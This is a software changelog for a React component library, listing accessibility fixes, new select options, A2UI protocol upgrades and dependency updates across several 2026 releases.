# Changelog

## vNext (2026--)

### Breaking changes

- **A snackbar with an action stays until it is answered.** It closed after the provider's five seconds, and a reader who needs longer than that to reach the button found it gone, which WCAG 2.2.1 rules out. A snackbar with an `actionLabel` and no `timeout` of its own now waits. Its usual time starts once the action has been pressed, and the × closes it at any moment. To keep the old behaviour, give the message a `timeout`; with `showClose={false}` on the provider, do so for any action a reader may ignore.

- **A question asked with `useMPConfirm` is announced as an alert dialog.** `confirm` and `alert` drew a plain `role="dialog"`, and `role="alertdialog"` is WAI-ARIA's name for a dialog that waits for an answer. It looks and closes as before. A test or a selector that finds the question by `role="dialog"` has to look for `alertdialog`.

### Added

- **`MPSelect` takes `multiple`, for a set of values instead of one.** `value`, `defaultValue` and `onValueChange` are then arrays, in the order the values were chosen, and their types follow `multiple`. A press on a row, or Enter or Space on it, toggles it and leaves the list open. The trigger reads the chosen labels joined by `, ` and keeps the width of its longest option, ending the labels in an ellipsis rather than growing. A form gets one entry under `name` for each value, and `required` asks for at least one.

- **`MPSelect` takes `indicator`, for how a chosen row is marked.** `'check'` is the tick and fill it has always drawn, and `'checkbox'` and `'radio'` put the library's own checkbox or radio on every row. `'checkbox'` is the default with `multiple` and only allowed there, and `'radio'` is only allowed without it. The `MPSelectIndicator` type names the three.

- **`MPSelect` takes `closeOnSelect` and `onOpenChange`.** `closeOnSelect` defaults to `!multiple`, so a single select still closes on a choice unless it is `false`, and a multiple one closes after every toggle when it is `true`. `onOpenChange` is called as the list opens and closes, and not for a choice that leaves it open.

### Changed

- **An `MPSelect` that is not `fullWidth` holds the width of the longest thing it could say.** It was as wide as its value, so choosing a shorter option pulled the field narrower under the pointer that chose it. It now measures every option, the placeholder and a floating label that rests on the value's line, as the Flutter select does, and a value longer than that ends in an ellipsis. A select that has to be narrower takes a width of its own through `className` or `style`.

- **The arrow keys in an `MPSelect` pass over a disabled row and go round the ends of the list.** They stopped on a disabled row, where Enter took nothing, and at the first and the last row. They now move to the next row that can be taken, from the last row to the first and back, and Home and End go to the first and the last row that can be taken, as the Flutter select does. The list still opens on a chosen row that is disabled.

- **The dependencies are current.** `@base-ui/react` moves to 1.10, `lucide-react` to 1.94, `highlight.js` to 11.13, `playwright` to 1.66, `vite` to 8.4.4, `vitest` to 5.1.2, `typescript-eslint` to 8.76, and the rest of the toolchain to its newest. The Base UI peer range stays `^1.7.0`. `lucide-react` has redrawn its link glyph, so `MPTextLink`, `MPChatBubble` and `ICONS.link` show the new one. The grammars `MPCodeBlock` fetches when it colours a block are 57.2 kB where they were 49.6, most of it in the CSS family.

### Documentation

- **`modal="trap-focus"` is described as it works.** The descriptions of `MPDialog` and `MPOverlay` said the page behind stayed scrollable and clickable. It scrolls, and the scrim still covers it, so a press lands on the scrim.

- **`MPToolbar` no longer names `MPButtonGroup` as a toolbar with one tab stop.** Each button of that group is a tab stop of its own. The page now names `MPToggleGroup` for a set of toggles, and shows how to draw Base UI's `Toolbar.Root` as an `MPToolbar`.

### Fixed

- **An `MPRadio` keeps its dot in a forced-colours mode.** The dot is a background, which a mode such as a Windows contrast theme replaces with the page's own, so a chosen radio looked like an empty one. It is now drawn in the system's colour for a selection, and a disabled one in its grey.

- **A disabled `MPFieldset` draws its controls as unavailable, and stops every one of them.** The native `<fieldset disabled>` blocked the form controls inside it and told no component, so a checkbox, a switch, a select or a button in a disabled group ignored a press and was drawn as if it took one. It does not reach an `MPSlider`'s track or an `MPColorPicker`'s square and bars at all, which are not form controls to a browser, and those went on changing the value. Every control now reads the group around it. A link drawn as a button is left alone, as a fieldset leaves one, and so is a dialog, a drawer or a popover declared inside the group.

- **An option of a disabled `MPRadioGroup` looks disabled.** The group stopped its options and only an option's own `disabled` changed how one was drawn, so the whole set kept its accent, its state layer and the pointer cursor.

- **An `MPToggle` with `disabled={false}` works inside a disabled `MPToggleGroup`.** A toggle's own prop is documented to win over its group's, and it did for how the toggle was drawn, while Base UI's group blocked the press all the same.

- **A disabled `MPButton`, `MPToggle` or `MPFloatingActionButton`, a blocked day and a blocked time row lose the pointer cursor.** Each carried both cursor classes, and the pointer comes later in the stylesheet, so the hand stayed on a control that could not be pressed.

- **An `MPCarousel` goes back to its slide when its owner turns a swipe down.** With a controlled `value` that did not follow `onValueChange`, the strip stayed on the slide the reader had swiped to while the dots named another, and the next change of `value` was drawn without a scroll.

- **`MPImage` calls `onStateChange` once for each state under `StrictMode`.** It was called from inside a state updater, which React runs twice there.

- **An `MPAnimateHeadline` keeps its beat while its parent renders.** An `onIndexChange` written inline is a new function on every render, and each one started the wait over, so a parent rendering more often than `interval` held the headline on its first line.

- **A confirmation answers `false` when its `MPConfirmProvider` unmounts.** The promise was left pending, so whatever awaited it, a spinner included, waited for good.

- **The text box of an `MPColorPicker` shows the colour again after it has been emptied.** Typing the same colour back, or picking the one that was cleared, is no change of value, so the box stayed empty beside a swatch that was filled.

- **`MPSkeleton` draws whole lines whatever `lines` is.** A fraction gave the last line full width, since no line was the last one, and `Infinity` threw. A fraction is now rounded down, and a number that is not finite draws one line.

- **An `MPProgressBox` with a `count` that is not finite draws one segment rather than throwing.**

- **An `MPRating` never gives more stars than it draws.** A `precision` that does not divide a star evenly, such as 0.4, was laid as three steps of 0.4 to a star, so the last star of five was worth 5.2. A star is now cut into the nearest whole number of equal parts, three thirds for 0.4, and always ends on its own number.

- **An `MPRating` of `NaN` reads as no rating.** An average of no ratings is `0 / 0`, and it was read out as "NaN of 5". A `count` that is not finite draws one star rather than throwing.

- **`MPPagination` takes a `count` straight from a division.** 25 rows at ten to a page are `2.5`, which drew a last page called 2.5. A fraction is now rounded up, a fractional `page` is rounded down, and a `count` that is not finite draws nothing.

- **`MPFilePicker` writes a file size that rounds up in the right unit.** 999,600 bytes read "1000 kB" and 9,960 read "10.0 kB". They now read "1.0 MB" and "10 kB".

- **A preset of `MPDateRangePicker` that ends outside its bounds is disabled.** A preset was applied whatever `minDate`, `maxDate` and `shouldDisableDate` said, so one press chose a range the calendar beside it refuses. A preset whose first or last day cannot be pressed is now drawn unavailable. One that only crosses a blocked day is not, as with two presses.

- **"Now" in `MPTimePicker` and `MPDateTimePicker` lands on a row the columns have.** At 10:37 with `minuteStep={15}` it chose 10:37 and left the minute column with nothing marked. It now chooses the last moment the steps allow, 10:30, which is never later than now. The button also asks `shouldDisableTime` about every column on screen, where it asked about the seconds alone, so a blocked hour or minute disables it.

- **A chart keeps its scale when `min` and `max` cannot be used as given.** A `min` above its `max` is read the other way round, an end that is not finite is read as not given, and an end pinned past everything measured opens a band beside it. Each of these drew an axis with no ticks or put the marks outside the plot.

- **`MPStatistic` draws no change from or to a figure that is not there.** A `value` or `previousValue` of `NaN` was written "NaN%".

- **An `aria-label` names the control it is written on.** `MPSelect`, `MPCombobox`, `MPNumberField`, `MPOtpField`, `MPCheckbox`, `MPSwitch`, `MPRadioGroup`, `MPRadio`, `MPFilePicker`, `MPColorPicker`, `MPTreeSelect` and the date and time pickers took one without a word and dropped it, since TypeScript checks no hyphenated attribute. It is a prop on each of them now, for a control with no visible `label`.

- **An `aria-label` on a container reaches the part that has a role.** On `MPTable` and `MPDataTable` it names the `<table>`, and `aria-labelledby` and `aria-describedby` go there with it. On `MPScrollArea` it makes the box that scrolls a named region, on `MPPanes` it makes the split a group, and on `MPScrollZone` and the charts it stands in for `label`. It used to land on a plain `<div>`, where nothing reads it.

- **The dialog a picker opens has a name.** The popup of `MPDatePicker`, `MPDateRangePicker`, `MPDateTimePicker`, `MPTimePicker`, `MPTreeSelect` and `MPColorPicker` was announced as a dialog and nothing else. It is named by the field's label or its `aria-label`, and so is the tree inside an `MPTreeSelect`.

- **A picker's button says its value and the line under it.** The label stood in front of what the button holds, so a screen reader heard "Starts at" and not the date, and neither `description` nor `errorMessage` was tied to it. Both are now its description, and an inline `MPColorPicker` and an `MPFilePicker` are groups named by their label.

- **`MPDialog`, `MPDrawer` and `MPPopover` take an `aria-label`, for one with no `title`.** An `MPTour` step with no title is named by its place in the tour.

- **The time an `MPTimePicker` or `MPDateTimePicker` reads out follows `hour12`.** A dial of twenty-four hours was announced in the locale's own clock, "9:30 PM" for 21:30.

- **An `MPEmpty` announces its message and not its buttons.** The live region was the root, which holds `action` too, so a list that emptied was read out with the name of the button under it. `role="status"` is on the glyph and the words now, and `role` still changes it or, as `undefined`, takes it away. A `<td>` given to `render` keeps being a cell.

- **The preview an `MPImage` opens has a name.** It was announced as a dialog and nothing else, and is named by `alt` now.

- **An `MPCodeBlock` reads left to right on a right-to-left page.** The code took the page's direction, so its punctuation came out at the wrong end of each line. The bar above it still follows the page.

- **The region an `MPCodeBlock` scrolls in takes the block's `aria-label`.** It landed on the outer element, which has no role. A `title` that is an element names the region too, where it left it without a name.

- **Comments and the bar's text in an `MPCodeBlock` meet 4.5:1 on the light theme.** They were at 4.1 and 4.0.

- **An `MPCodeBlock` draws `rawToggle` only where there is colour to take off.** The button was there for a language with no grammar, and pressing it changed nothing. A bar that would hold nothing is not drawn either, and a `language` such as `constructor` is a word and no longer looked up on the table's prototype.

- **The hidden table behind a chart says what its figures are in.** A `yAxis` with a `label`, which is usually the unit, was drawn beside the plot and missing from the table a screen reader is given. It is written after each series now, as in "Revenue (USD)".

- **Escape on a chart in a dialog closes the reading first and the dialog second.** One press closed both, and with no reading open the chart cancelled the key all the same.

- **The link preview in an `MPChatBubble` is written in the bubble's full ink.** The site and the description were dimmed to 70% and 80%, which fell under 4.5:1 on a filled bubble. Their size still sets them apart from the title.

- **An `MPAnimateBlink` never flashes more than three times a second.** That is the limit of WCAG 2.3.1, and a short `duration`, or a negative `durationStep` over a set of children, went past it. No cycle is shorter than 334ms now.

- **A destination of an `MPBottomNavigation` that opens in another tab leaves the bar where it is.** A press with Ctrl, Cmd, Shift or Alt, or on an item with `target="_blank"`, moved the current item although the reader stayed on the page. This holds for `MPFloatingBottomNavigation` as well.

- **An `MPTreeView` draws its focus ring on one row.** With the focus on an open branch every row under it had a ring too.

- **A press beside a branch of an `MPTreeView` does nothing, and one with a modifier on a link opens the link alone.** A press in the indent chose and shut the row above it, and a Ctrl or Cmd press on a row with an `href` chose the row on the page that was left behind.

- **The arrow keys at the ends of an `MPTreeView` no longer scroll the page.** A press with Alt, Ctrl or Cmd is left to the browser, so Alt and the left arrow go back a page.

- **A pointer over a field no longer lights the buttons inside it.** The steppers of an `MPNumberField`, the × and the chevron of an `MPCombobox`, the × of a picker and any button in an `MPTextField` drew their hover and press washes for the whole field. The same happened to every control inside an element a page gave Tailwind's `group` class. A wash answers to its own control now.

- **An `MPForm` says what is wrong with a field that has a `description`.** A name in `errors`, or a required field left empty, turned the field red and left the description under it. The message takes its place now, as an `errorMessage` always has.

- **An `MPForm` knows every field in the library.** `MPSlider`, `MPRating`, `MPCalendar`, `MPFilePicker` and the `inline` `MPColorPicker` were missing from the values `onSubmit` receives, and an error under their `name` was never shown. They are in both now: a slider and a rating as numbers, a calendar as its ISO date, and a file picker as a `File[]` whether it holds one file or none. A required `MPRating`, `MPFilePicker` or inline `MPColorPicker` left empty holds the submit back and takes the focus.

- **A picker's trigger is described by an error the form gave it.** Only the picker's own `errorMessage` was announced with it.

- **The focus ring is back on five controls that lost it.** A step of an `MPStepper`, the trigger of an `MPImage` with `preview`, the drop zone and the remove buttons of an `MPFilePicker` and a link in a panel of an `MPNavigationMenu` drew nothing when they were reached with the keyboard.

- **Six more controls take off what the browser puts on them.** On a page with no reset of its own, the close button of an `MPDialog`, the action and the × of a snackbar, the remove buttons of an `MPFilePicker` and the search boxes of an `MPCommandPalette` and an `MPTreeSelect` kept the native border, fill or type size.

- **The `arrow` of an `MPTooltip`, `MPPopover` and `MPHoverCard` can be seen.** It stood one pixel out of the sheet above and below its trigger, and not at all beside it. It is drawn at its full size on all four sides.

- **An `MPTypography` with `lines={1}` ends in an ellipsis at `caption` and `overline` too.** Those are a `<span>`, which never runs out of room, so the text ran on.

- **Components inside something scaled measure in one kind of pixel.** Under a `transform: scale()`, such as a dialog that is still opening, a drag moved an `MPSidebar`, an `MPPanes`, a column of an `MPDataTable` or an `MPScrollZone` by the wrong distance, the buttons of an `MPScrollZone` stopped inside an item, an `MPAnchor` missed its heading, and the charts read a column beside the one under the pointer. An `MPPanes` and an `MPMockup` that mounted while a dialog opened also kept the smaller size they measured.

- **An `MPDataTable` reports a page only when it changes.** Every letter typed into its search called `onPageChange(1)`, on page one and in a table with no pages as well, so a caller fetching a page fetched one for each. A column keyed with a word every object has, such as `constructor`, keeps its own width.

- **An `MPGaugeChart` with a `format` writes nothing for `NaN`.** It wrote the bottom of the scale as if that had been measured.

- **An `MPMeter` writes no number for `NaN`.** It read 0%, as if that had been measured.

- **An A2UI chart takes a series' colour only when it is one of the four.** A series read out of the data model is not held to the schema, and whatever it had for a `color` went into the chart's styles.

## 1.14.0 (2026-11-10)

This release moves `material-plus-ui/a2ui` to version 1.0 of the A2UI protocol, on its SDK at 0.15, which is its one breaking change and reaches only a project that imports that subpath; the catalog also draws what v1.0 added and loads media only from addresses a page should load. `MPConfigProvider` sets the library's own words, the floating label, the first day of the week and the server locale for everything under it, and reads the direction off the document, and `MPDialog` and `MPDrawer` take a class for the part that scrolls. The rest are fixes: focus rings and floated labels that a scroll container cut off, in `MPDialog`, `MPDrawer`, `MPScrollArea`, `MPCollapsible` and `MPScrollZone`, and a placeholder that flashed over its rising label.

### Breaking changes

- **`material-plus-ui/a2ui` speaks version 1.0 of A2UI, on the SDK at 0.15.** `@a2ui/react` and `@a2ui/web_core` are optional peers at `^0.15.0` now; upgrade the two together. A project that does not import the subpath is not affected. What a project and its agent will notice:
  - `A2UI_BASIC_CATALOG_ID` is `https://a2ui.org/specification/v1_0/catalogs/basic/catalog.json` and `MP_A2UI_CATALOG_ID` is `https://material-plus.cdget.com/a2ui/v1_0/catalog.json`, and both catalogs declare protocol version `1.0`. The agent sends `"version": "1.0"` on every message, binds a value with `{ "@path": "/…" }` and calls a function with `{ "@call": "…" }`. A v0.9 payload is refused.
  - `Text` has no `h1` to `h5` variants. A heading is a line of Markdown, `## Like this`, and is drawn as that heading of the type scale with or without a Markdown renderer.
  - `TextField` has no `validationRegexp`. A pattern is a `regex` check among the field's `checks`.
  - Code of your own imports the SDK from `@a2ui/react` and `@a2ui/web_core/v1_0`, and types a message as `AgentToRendererMessage`, as the examples in the guide do.
  - The SDK cannot be loaded outside a browser. `@a2ui/react` 0.15 defines a custom element as it loads, so a server render that imports the subpath throws `HTMLElement is not defined`. Load the module that renders surfaces on the client alone, such as with `dynamic(…, { ssr: false })` in Next.js.
  - The SDK is heavier. The basic catalog with the SDK is 148.3 kB gzipped against 95.3 on 0.12, and with the five components of this library's own 173.2 against 120.3. The catalog's own part is 40.6 kB.

  The schema published at `MP_A2UI_CATALOG_ID` is now the document the SDK writes with `Catalog.toJson()`, the same one `getRendererCapabilities` sends an agent, and it names the protocol's common types by their full address. The v0.9 document stays at its old address for the releases that name it.

### Added

- **The A2UI catalog draws what v1.0 added to the basic components.** `TextField` shows `placeholder` once its label has risen, `Video` shows `posterUrl` before it plays, and `Slider` with `steps` stops only on those steps and draws a tick at each. `accessibility` carries `live` and `hidden` through as `aria-live` and `aria-hidden`.

- **An A2UI `Text` draws its Markdown through `MarkdownComponentContext`.** A React component given to `@a2ui/react`'s `MarkdownComponentContext` is handed the text and renders it inside the application's own tree, so it reads the application's context. It wins over a function in `MarkdownContext`, as it does in the SDK's own `Text`. Formatted text of either kind is drawn in a `<div>` carrying the type scale rather than a `<p>`, which held the renderer's paragraphs inside a paragraph.

- **`MPConfigProvider` takes `labels`, for the words the library says on its own behalf.** It is keyed by namespace, the same shape `registerMPMessages` takes, and is a partial: `labels={{ alert: { dismiss: 'Hide' } }}` renames one button for the whole subtree and leaves every other word as the locale has it. A component's own `labels` still wins, and nested providers merge a word at a time.

- **`MPConfigProvider` takes `floatingLabel` and `weekStartsOn`.** `floatingLabel={false}` keeps the label of every field under it in the notch from the start, in `MPTextField`, `MPSelect`, `MPCombobox`, `MPNumberField`, `MPColorPicker`, `MPTreeSelect` and the date and time pickers. `weekStartsOn` sets the first day of the week in `MPCalendar`, `MPDatePicker`, `MPDateRangePicker` and `MPDateTimePicker` instead of asking the locale. A component's own prop still wins over both.

- **`MPConfigProvider` takes `serverLocale`**, the same value `MPLocaleProvider` takes, so a server-rendered application that already has one provider does not need the other for it. It is ignored when the provider or one above it names a `locale`.

- **`MPDialog` takes `classNames.body`**, for the part that scrolls. Its padding, its scrolling and the room it keeps at its edges are its own, and no class on the dialog reached it except through the shape of the markup.

- **`MPDrawer` takes `classNames.body`**, for the part that scrolls, on a modal drawer and on a standard one alike.

### Changed

- **An A2UI `Image`, `Video` or `AudioPlayer` loads only an `http:`, `https:`, relative or `data:` address.** The URL a payload names, and a video's `posterUrl`, go through the SDK's own `sanitizeMediaUrl`, the rule the protocol's reference renderer applies to the same components. A `javascript:`, `blob:` or `file:` address, or one that starts `//`, is dropped and the element is drawn with no source. An application that binds its own `blob:` URL into a surface hands it a `data:` URL instead. A Content Security Policy is still what limits the hosts.

- **The dependencies are current.** `lucide-react` moves to 1.70, A2UI's SDK to 0.15, `playwright` to 1.65, `vite` to 8.3.7, `vitest` to 5.1, `@vitejs/plugin-react` to 6.3, `typescript-eslint` to 8.72.2, React to 19.3.1, Tailwind to 4.3.5, and the rest of the toolchain to its newest. The Base UI peer range stays `^1.7.0`.

  None of it moves this library's own figures. `MPButton` is still 3.8 kB and every export 139.5 kB, and `lucide-react` 1.70 costs nothing measurable. The whole stylesheet is 175.9 kB where it was 176.1 on Tailwind 4.3.3, and still 23.9 kB compressed.

- **`MPConfigProvider` with no `dir` reads the direction off the document.** It gave Base UI no direction at all, so on a page with `dir="rtl"` on `<html>` the slider's handle sat one handle-width off its value and the arrow keys of the menus, the select and the slider ran left to right until `dir="rtl"` was also given to the provider. It now passes the document's computed direction to Base UI and follows it when it changes, and still renders no element. A provider nested in one that was given a `dir` keeps that one, and so does one under a Base UI `DirectionProvider` that says `rtl`. A subtree that has to run left to right inside a right-to-left document gives the provider `dir="ltr"`.

### Fixed

- **A field's placeholder no longer flashes over its rising label.** The placeholder appeared the moment an empty field with a floating label took the focus, while the label was still on its line for the first few frames of its rise, so the two were drawn over each other for about 55ms. The placeholder now waits 100ms, half the label's transition, by which time the label is clear of the line, and goes the moment the label starts back down. This holds for `MPTextField`, `MPNumberField`, `MPCombobox`, `MPSelect`, `MPColorPicker`, `MPTreeSelect` and the date and time pickers. A field whose label starts up, or that has none, shows its placeholder at once as before.

- **A field at the top of an `MPDialog` body shows its floated label whole, and a button at its top or bottom shows its focus ring whole.** The body is a scroll container, so it clips at its edges, and it kept no room inside them. A label that has risen to the border sits half above its field, so the body cut off 6px of it, and it cut off the whole of a focus ring at its top and bottom. It now keeps room for both, and the gaps around it give that room back, so nothing on the sheet moves.

- **A field at the top of an `MPDrawer` body shows its floated label whole.** The body kept 4px inside its edges for a focus ring, and a label that has risen to the border rises 6px above its field, so the top 2px were cut off. It now keeps room for the label as well, and the gaps around it give that room back, so nothing on the panel moves.

- **An `MPScrollArea` shows a focus ring when the box itself takes the focus.** The box is a tab stop, so it can be scrolled from the keyboard, but it had no ring of its own. The browser's ring sat just outside it, where the area clips, so none of it showed. The ring is now drawn 2px outside the box, where the Flutter package draws it. Firefox before 121 still draws none.

- **A trigger of your own on an `MPCollapsible` shows its focus ring.** The sheet clipped everything in it, and a trigger handed to `trigger` sits against the sheet's edges, so the ring drawn outside the trigger was cut off on all four sides. Under a trigger of your own the sheet no longer clips. The panel follows the sheet's lower corners while it opens and closes, and still crops content with `padded={false}` at those corners. A trigger that paints its own square background is no longer cropped to the sheet's corners. The default header is unchanged.

- **A child of an `MPScrollZone` shows its whole focus ring.** The strip clipped at its children's own edges, so a ring drawn outside a button or a chip in it was cut off at the top, at the bottom and at whichever end it was against. The strip now keeps 4px of room round its children and gives it back, so nothing moves, and a child that a press of the buttons, a snap or the focus brings into view lands 4px clear of the edge.

## 1.13.0 (2026-11-05)

This release comes out of running the library in `examples/electron`, a desktop app now in the repository that puts every component on real screens. A string `shortcut` on a menu row is written in `MPShortcut`'s notation, the one change a project will notice without having met a bug. The rest are fixes from those screens: components that ran past the edge of a phone, a floated field label that wrapped over its border, an `MPTour` card and an `MPTabs` indicator that stayed behind, and shortcuts, dates and times that a right-to-left page reordered.

### Changed

- **A string `shortcut` on a menu row is written in `MPShortcut`'s notation.** `MPMenuItem`, `MPMenuCheckboxItem` and `MPMenuRadioItem` printed a string as it was given, so the `Mod+N` the documentation's menubar wrote, which `MPCommandPalette` already reads that way, came out as the letters `Mod+N`. A string now reads `⌘N` on a Mac and `Ctrl+N` everywhere else, as text rather than key caps, and is read out by the names of its keys; one with no key name in it, such as `⌘C`, is drawn as it is, and a node is drawn as it always was.

### Fixed

- **A progress ring shows whole in the leading slot of an `MPPill`.** The slot is a glyph's size, 20px on a medium pill, and the smallest `MPProgressCircular` is 24px across, so the circle the slot is clipped to kept half a pixel of the ring's stroke. A child larger than the slot, and the `<svg>` inside it, are now held to the slot and drawn smaller, and a glyph that fits is drawn at its own size.

- **An `MPOtpField` fits a phone.** Its slots kept the width of their rung, so six medium slots, 328px wide, ran past the edge of a 360px phone with 24px margins, and a grouped code further still. The field is never wider than its parent now, and the slots narrow to fit, all by the same amount, keeping their height.

- **An `MPPagination` too wide for what holds it goes on to a second line.** Eleven cells, which a long list with its edges shown has, ran past the edge of a phone. The cells wrap now, every line centred.

- **A floated field label longer than its field stays on one line.** In an `MPSelect` as wide as its value, or any outlined field narrower than its label, the label that had risen to the border wrapped into two or three lines over it. It is cut short with an ellipsis now, as the resting label already was and as a Flutter field's is, and the gap in the border is cut to the same width.

- **A horizontal `MPNavigationMenu` wider than its room scrolls along.** Three items with panels ran past the edge of a phone. The bar scrolls sideways now, with its scrollbar hidden as `MPScrollZone`'s is, and an item the keyboard reaches is scrolled into view; the scroller reaches past the bar by the focus ring's width, so a ring at the edge is not cut off, and a bar that fits takes the room it took before.

- **A shortcut reads left to right on a right-to-left page.** `MPShortcut` laid its caps out the page's way, so `Ctrl+Shift+P` came out `P + Shift + Ctrl`, and a menu row's `⌘⇧P` came out `P⇧⌘`, while `Ctrl+Shift+P` written as text stayed as it was. Both are isolated left to right now, as Arabic and Hebrew write a shortcut.

- **A date or a time a picker shows reads in its own language's direction.** On a page laid out the other way it was reordered: a Korean `2026. 11. 5.` on an Arabic page read `.5 .11 .2026`, `3:30 PM` read `PM 3:30`, and the two ends of an `MPDateRangePicker` came out each reversed. The value in `MPDatePicker`, `MPTimePicker`, `MPDateTimePicker` and `MPDateRangePicker` is now isolated in a `<bdi>`, which takes the direction of its first letter, and the field keeps the page's alignment.

- **An `MPTour` card moves to each step's target.** Base UI reads a function `anchor` once, when the popup opens, and the tour's popup stays open from the first step to the last, so every card hung from the first step's target, or from the middle of the window when the first step had none, while the hole in the dimming moved on without it. The card now hangs from the target of the step it shows.

- **`MPTabs` keeps its indicator under the chosen tab when `MPConfigProvider`'s `dir` changes.** The indicator's place is measured, and Base UI measured it again only when a tab changed size. Turning the page round moves every tab and resizes none, so the indicator stayed on the far side of the bar until something else moved it. The bar's overflow fade is measured again at the same moment.

## 1.12.0 (2026-10-30)

This release moves `material-plus-ui/a2ui` to version 0.12 of A2UI's SDK, which is its one breaking change and reaches only a project that imports that subpath. The dependencies are current, a disabled `MPAccordion` section and `MPCollapsible` look disabled on every Base UI version the package supports, and the documentation now covers `material_plus_ui`, the Flutter package, which starts at this same version number.

### Breaking changes

- **`material-plus-ui/a2ui` needs A2UI's SDK at 0.12.** `@a2ui/react` and `@a2ui/web_core` are optional peers at `^0.12.0` now, because 0.12 changed the `Catalog` constructor the catalogs are built with; upgrade the two together. A project that does not import the subpath is not affected. Three things a project will notice come from the SDK rather than from this library:
  - A `List` no longer takes `listStyle`. The specification's `List` never had it, the SDK dropped it in 0.12, and a payload that still sends one is refused, so an A2UI list is always an unmarked `<ul>`.
  - The eleven arithmetic and comparison functions the specification does not define, such as `add`, `equals` and `contains`, are gone from the basic catalog. A project whose agent calls them registers its own through `createMPA2uiCatalog`'s `functions`.
  - `MessageProcessor` no longer infers its component type from the catalogs, so `A2uiSurface` refuses its surfaces in TypeScript unless the processor is written `new MessageProcessor<ReactComponentImplementation>([…])`.

  The SDK also checks every component against its schema as `updateComponents` arrives, so a payload missing a required prop, such as a `Button` with no `action`, is refused rather than drawn. The schema published at `MP_A2UI_CATALOG_ID` is generated from the same SDK and says the same: `Button` requires `action`, `List` has no `listStyle`, the input components no longer list `isValid` and `validationErrors`, and fourteen functions remain.

### Changed

- **The dependencies are current.** `@base-ui/react` moves to 1.9, `lucide-react` to 1.54, A2UI's SDK to 0.12, `playwright` to 1.64, `vite` to 8.3.4, `typescript-eslint` to 8.71.1, and the rest of the toolchain to its newest. `eslint`, `@eslint/js`, `typescript` and `zod` are deliberately held where they were, and the Base UI peer range stays `^1.7.0`: nothing here needs 1.9.

  None of it moves this library's own figures. `MPButton` is still 3.8 kB and every export 138.3 kB. Base UI 1.9 is heavier where a menu is drawn: `MPMenu` with Base UI bundled in is 60.2 kB gzipped against 51.2 on 1.8, which takes ten components from 96.0 kB to 105.2. A2UI's SDK adds 16.6 kB at 0.12, so the basic catalog with the SDK is 95.0 kB where it was 78.4.

- **`MPCombobox` takes a `readonly` array for `value` and `defaultValue`.** `MPToggleGroup`, `MPSegmentedButton` and `MPSlider` already did, and Base UI's own combobox does from 1.9. The field copies the array before keeping it, so a frozen one works too.

### Documentation

- **The documentation covers Flutter too.** The same components now ship for Flutter as `material_plus_ui` on pub.dev, and every page on the site has a framework switch that shows the React or the Flutter half. This package now lives in `packages/react` of the repository; what is published to npm is unchanged.

- **The A2UI guide follows SDK 0.12.** Its examples give `MessageProcessor` its type argument, it names `getRendererCapabilities` for the capabilities message, since `getClientCapabilities()` with no versions now throws, and the size table is measured again.

### Fixed

- **A disabled `MPAccordion` section or `MPCollapsible` looks disabled on Base UI 1.7 and 1.8.** Those versions put `aria-disabled` on a disabled trigger and no `disabled` attribute, so the 38% title and the plain cursor, which were keyed on `:disabled`, never applied: the section ignored a press and was drawn as if it took one. Both are keyed on `data-disabled` now, which every version sets. On Base UI 1.9 a disabled trigger also leaves the tab order, as a disabled button does.

- **An A2UI `List` is a list to Safari's screen reader.** It takes the markers off its `<ul>`, and Safari drops the list role from a list without them, so an unmarked A2UI list was not announced as a list there. It says `role="list"` now, as `MPList` does.

- **The catalog schema at `MP_A2UI_CATALOG_ID` names the protocol's definitions by their full address.** Its references were a relative `common_types.json`, which resolves beside the file on `material-plus.cdget.com`, where nothing is served. They point at `https://a2ui.org/specification/v0_9/common_types.json` now, the address the specification's own basic catalog uses.

## 1.11.0 (2026-10-07)

Most of this release closes the distance between what a component was said to do and what it did. A required picker now tells a screen reader it is required, holds a form's submit back while nothing is chosen, and reaches `MPForm`'s `errors` and `onSubmit` under its `name`. Props that were accepted and then lost, such as the `variant` an `MPButtonGroup` gives its icon buttons and `aria-label` on `MPTextField`, now take effect, and descriptions that promised what no component did now describe the components. `MPSegmentedButton` is the one breaking change: it is MD3's 40px at `md`, so a set at the default size is smaller than before. A new page, Design › Spec coverage, lists how far each component follows Material Design 3.

### Breaking changes

- **`MPSegmentedButton` is MD3's 40px at `md`, on a ladder of its own.** It took the control ladder a button walks, which put the specification's 40dp at `sm` and made the default a 56px pill. Its rungs are now 32, 36, 40, 48 and 56px. What `sm` drew is now `md`, and what `md` drew is `xl`: pass `size="xl"` to keep a 56px set. There is no 64px or 72px set any more.

### Changed

- **`color` on `MPTable` and `MPTreeSelect` is deprecated, because it never did anything.** A table's rows are neutral on purpose, since a table that tints its rows colours its data, and a tree select's chosen row is `secondary-container`, as an `MPSelect`'s chosen option is. Both props still compile, and both are due to be removed in the next major version.

- **An indeterminate `MPProgressLinear` moves on the library's own motion tokens.** Each bar's leading and trailing edge now travel separately, the head on `standard` and the tail on `standard-accelerate`, over a cycle of two `extra-long4`s, so a page that retunes its motion retunes the indicator with it. It is still a long sweep followed by a short one that catches up; the timing is new.

- **`MPTreeSelect` searches the way `MPCombobox` does.** It folded case and nothing else, while the combobox matches through Base UI's collator, so "malaga" found "Málaga" in one and not in the other. Both now leave case, accents and punctuation out of the comparison, and both compare in the language of `locale` — the combobox fell back to the browser's before, which need not be the one the field is written in.

### Documentation

- **A page on how far the library follows the specification.** Design › Spec coverage lists, component by component, what Material Design 3 and M3 Expressive define, which of it is here, what the library adds, and what Material UI offers for the same need.

- **The colour page says twenty-nine roles, not five.** It still described the five an outlined text field reads, from before the rest of the library arrived.

- **`MPButton` and `MPFloatingActionButton` no longer say MD3 dropped the ripple and the FAB menu.** MD3 still draws a ripple on press, and M3 Expressive added a FAB menu of labelled actions in 2025. Neither is drawn here, for the reasons each page gives.

- **Descriptions that disagreed with their components now say what the components do.**
  - An `MPBadge` with no `content` is hidden, as a count of zero is; the dot is `dot`. It never drew a dot on its own.
  - `MPSnackbarProvider`'s six stacks share one live region, there is no 344dp minimum on the plate, and the × is 20px at `md`.
  - An uncontrolled `MPStepper` moves when a step is pressed, with or without `onActiveChange`.
  - `MPHoverCard` opens on keyboard focus too, after the same `delay` as a pointer.
  - `color` on `MPList` and `MPCommandPalette` does not tint the hover; the state layer is the row's own ink, as everywhere else.
  - `MPSidebar` is on the bar ladder `MPHeader` and `MPFooter` use, not the container one.
  - `MPProgressLinear`'s groove is `on-surface` at 12%, not the family's container tone, and `MPProgressCircular` stops on a partial arc under `prefers-reduced-motion`.
  - `MPAvatar`'s square corners are smaller on the two smallest rungs, and an `MPButton`'s glyphs keep the size they were given.
  - `MPTextField`'s `id` is not derived from `name`, and its password toggle is named "Show the password" and "Hide the password".
